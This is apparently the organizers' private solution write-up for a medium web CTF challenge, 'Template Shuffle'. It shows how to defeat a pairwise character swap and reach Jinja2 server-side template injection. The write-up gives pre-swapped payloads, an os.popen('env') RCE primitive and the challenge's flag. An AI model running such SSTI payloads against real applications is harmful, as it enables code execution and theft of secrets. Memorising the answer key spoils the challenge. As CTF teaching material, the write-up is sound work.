# Template Shuffle — Solution (private)

**Category:** Web · **Difficulty:** Medium
**Flag:** `Securinets{t3mpl4t3_5huffl3_55t1_m4st3r}`

## Overview

`C4rdF4ct0ry` is a greeting-card generator. The recipient's name is echoed back
inside the card. No source code is given to players.

Two things have to be discovered:

1. **The input is transformed.** The "vintage printer" swaps every adjacent pair
   of characters before printing: `abcd → badc`, `hello → ehllo` (odd last char
   stays). Players notice this by submitting a known string and reading the card.
2. **The transformed text is rendered as a Jinja2 template** (SSTI), because the
   backend does `render_template_string(swap_pairs(name))`.

## Exploitation

Because pairwise swapping is **its own inverse**, to get a payload `P` to render,
submit `swap_pairs(P)` — the app swaps it back to `P`.

### Step 1 — detect the transformation
Submit `abcdef`, the card shows `badcfe`. → adjacent-pair swap.

### Step 2 — confirm SSTI
Desired payload `{{7*7}}`. Pre-swap it to `{{*7}7}` and submit.
Card renders `49`. ✅

### Step 3 — read the flag
The flag lives in `app.config["FLAG"]`. Desired payload:

```
{{ config["FLAG"] }}
```

Pre-swap it and submit the result:

```
{{c noif[gF"AL"G ]}}
```

The printer "un-shuffles" it back to `{{ config["FLAG"] }}`, Jinja2 renders it,
and the card reveals the flag.

> Any SSTI primitive works once the swap is understood — `self.__init__...`,
> `config`, `{{ cycler.__init__.__globals__.os.popen('env').read() }}`, etc.
> `config["FLAG"]` is the simplest intended path.

## Automated solver

```bash
python solve.py http://<host>:<port>
```

`solve.py` applies the swap to any payload automatically, probes `{{7*7}}`, then
extracts the flag.

## Notes for organizers

- The flag is injected via the `FLAG` env var (Dockerfile / compose), not
  hard-coded in `app.py` — the committed default is a fake test flag.
- The container runs as an unprivileged user with `cap_drop: ALL`,
  `no-new-privileges`, read-only FS and memory/pid limits, since SSTI → RCE is
  possible by design.
